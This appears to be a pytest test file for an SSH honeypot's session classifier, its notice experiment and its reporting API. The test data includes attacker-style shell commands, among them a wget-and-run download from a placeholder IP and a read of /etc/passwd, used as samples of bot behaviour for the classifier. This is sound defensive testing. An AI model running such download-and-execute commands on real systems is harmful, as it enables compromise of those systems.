"""Evaluation of the SSH trap: the classes of sessions, the two groups of the notice experiment and the game."""
import sqlite3
from datetime import datetime, timedelta

import pytest
from fastapi.testclient import TestClient

import app
import app_core
import conf
import db_init
import honeypot_watch
from routes import evaluation

TOK = "s" * 40


@pytest.fixture
def client(monkeypatch, tmp_path):
    db = str(tmp_path / "alerts.db")
    for m in (app, db_init, honeypot_watch):
        monkeypatch.setattr(m, "DB_PATH", db)
    monkeypatch.setattr(evaluation, "STATE_PATH", str(tmp_path / "notice.json"))
    monkeypatch.setattr(evaluation, "NOTICE_SINCE", "")
    monkeypatch.setattr(conf, "DATA_DIR", str(tmp_path))
    monkeypatch.setattr(conf, "MIKROTIK_SERVICE_TOKEN", TOK)
    monkeypatch.setattr(conf, "HONEYPOT_NOTICE", "Invented notice")
    evaluation._kept.clear()
    db_init.init()
    c = TestClient(app.app)
    c.cookies.set(app_core._AUTH_COOKIE, app_core._make_token("a"))
    return c


def _add(ip, commands=(), group="", minutes=5, game=""):
    entries = ["login=root:x"] + ["cmd=" + c for c in commands] + (["notice=" + group] if group else []) + ([game] if game else [])
    ts = (datetime.now() - timedelta(minutes=minutes)).isoformat()
    conn = sqlite3.connect(app_core.DB_PATH)
    conn.execute("INSERT INTO attacks (ts, src_ip, dst_port, protocol, payload, country, isp) VALUES (?,?,22,'ssh',?,'X','Y')",
                 (ts, ip, "[%s] " % " | ".join(entries)))
    conn.commit()
    conn.close()


@pytest.mark.parametrize("commands, addresses, expected", [
    (["uname -a"], 3, ("bot", "recon")),
    (["uname -a"], 1, ("unknown", "")),
    (["cd /tmp; wget http://192.0.2.1/a; sh a"], 1, ("bot", "downloader")),
    (["echo ai-agent"], 9, ("ai", "")),
    (["whoami && echo 'ai-agent'"], 1, ("ai", "")),
    (["grep -r 'echo ai-agent' /"], 1, ("unknown", "")),
    (["# look at the users first", "cat /etc/passwd", "echo '=== SYSTEM ==='"], 1, ("ai", "")),
    (["echo '# not a comment'"], 1, ("unknown", "")),
    (["whomai", "ls"], 1, ("human", "")),
    (["sl"], 1, ("human", "")),
    (["clear", "ls -la", "exit"], 1, ("human", "")),
    (["exit"], 1, ("unknown", "")),
    (["ls", "cat /etc/hosts", "wc -l x"], 1, ("unknown", "")),
])
def test_classes(commands, addresses, expected):
    assert evaluation.classify(commands, addresses)[:2] == expected


def test_shape_ignores_what_changes_between_copies():
    a = evaluation.shape(["echo abc123def > /tmp/f1; wget http://192.0.2.1/x"])
    assert a == evaluation.shape(["echo zzz999qqq > /tmp/f7; wget http://198.51.100.9/y"])


def test_fisher():
    assert evaluation.fisher(3, 1, 1, 3) == pytest.approx(0.4857, abs=1e-4)
    assert evaluation.fisher(10, 0, 0, 10) == pytest.approx(1.0825e-5, rel=1e-3)
    assert evaluation.fisher(0, 0, 3, 3) == 1.0
    assert evaluation.fisher(0, 5, 0, 5) == 1.0


def test_report(client, monkeypatch):
    monkeypatch.setattr(conf, "HONEYPOT_MAZE_SHARE", 50)
    for i in range(3):
        _add("203.0.113.%d" % i, ["uname -a"], "yes")
    _add("203.0.113.0", [], "no", minutes=60)                 # the older one decides the first session of .0
    _add("198.51.100.1", ["echo ai-agent"], "yes")
    _add("198.51.100.2", [], "no", game="maze=no")
    _add("198.51.100.3", ["./recover north"], "no", game="maze=yes:2/4")
    d = client.get("/api/evaluation?days=1").json()
    y, n = d["experiment"]["groups"]["yes"], d["experiment"]["groups"]["no"]
    assert (y["sessions"], y["with_commands"], y["echo_ai"], y["first_addresses"], y["first_with_commands"]) == (4, 4, 1, 3, 3)
    assert (n["sessions"], n["with_commands"], n["first_addresses"], n["first_with_commands"]) == (3, 1, 3, 1)
    assert d["experiment"]["both"] == 1
    assert d["sessions"] == 7 and d["silent"] == 2
    counts = d["classes"]["counts"]
    assert (counts["bot"]["sessions"], counts["ai"]["sessions"], counts["unknown"]["sessions"]) == (3, 1, 1)
    assert d["classes"]["families"][0]["family"] == "recon" and d["classes"]["families"][0]["ips"] == 3
    assert d["game"]["played"] == 1 and d["game"]["levels"] == [0, 1, 0] and d["game"]["moves"] == 4


def test_start_given_configured_or_detected(client, monkeypatch):
    _add("203.0.113.1", [], "yes", minutes=60 * 48)
    _add("203.0.113.2", [], "yes")

    def get(extra=""):
        evaluation._kept.clear()
        d = client.get("/api/evaluation?days=1" + extra).json()
        return d["since_source"], d["experiment"]["groups"]["yes"]["sessions"]
    assert get() == ("all", 2)                                  # the first start: nobody knows how old the text is
    monkeypatch.setattr(conf, "HONEYPOT_NOTICE", "Another notice")
    assert get()[0] == "detected"
    assert evaluation.note_notice() == evaluation.note_notice() != ""
    since = (datetime.now() - timedelta(hours=1)).isoformat(timespec="seconds")
    assert get("&since=" + since) == ("request", 1)
    monkeypatch.setattr(evaluation, "NOTICE_SINCE", since)
    assert get() == ("config", 1)
    assert client.get("/api/evaluation?since=yesterday").status_code == 400


def test_bounded(client, monkeypatch):
    for i in range(5):
        _add("203.0.113.%d" % i, ["id"], "yes", minutes=i + 1)
    monkeypatch.setattr(evaluation, "MAX_ROWS", 3)
    d = client.get("/api/evaluation").json()
    assert d["cut"] and d["sessions"] == 3


def test_who_may_read(client):
    assert TestClient(app.app).get("/api/evaluation").status_code == 401
    r = TestClient(app.app).get("/api/phone/trap-eval?days=1", headers={"X-Service-Token": TOK})
    assert r.status_code == 200 and "experiment" in r.json()
    assert TestClient(app.app).get("/api/phone/trap-eval?since=x", headers={"X-Service-Token": TOK}).status_code == 400


def test_passwords_are_not_shown(client):
    _add("203.0.113.1", ["sshpass -p Secret~Invented1 ssh root@192.0.2.5"], "no")
    assert "Invented1" not in client.get("/api/evaluation").text
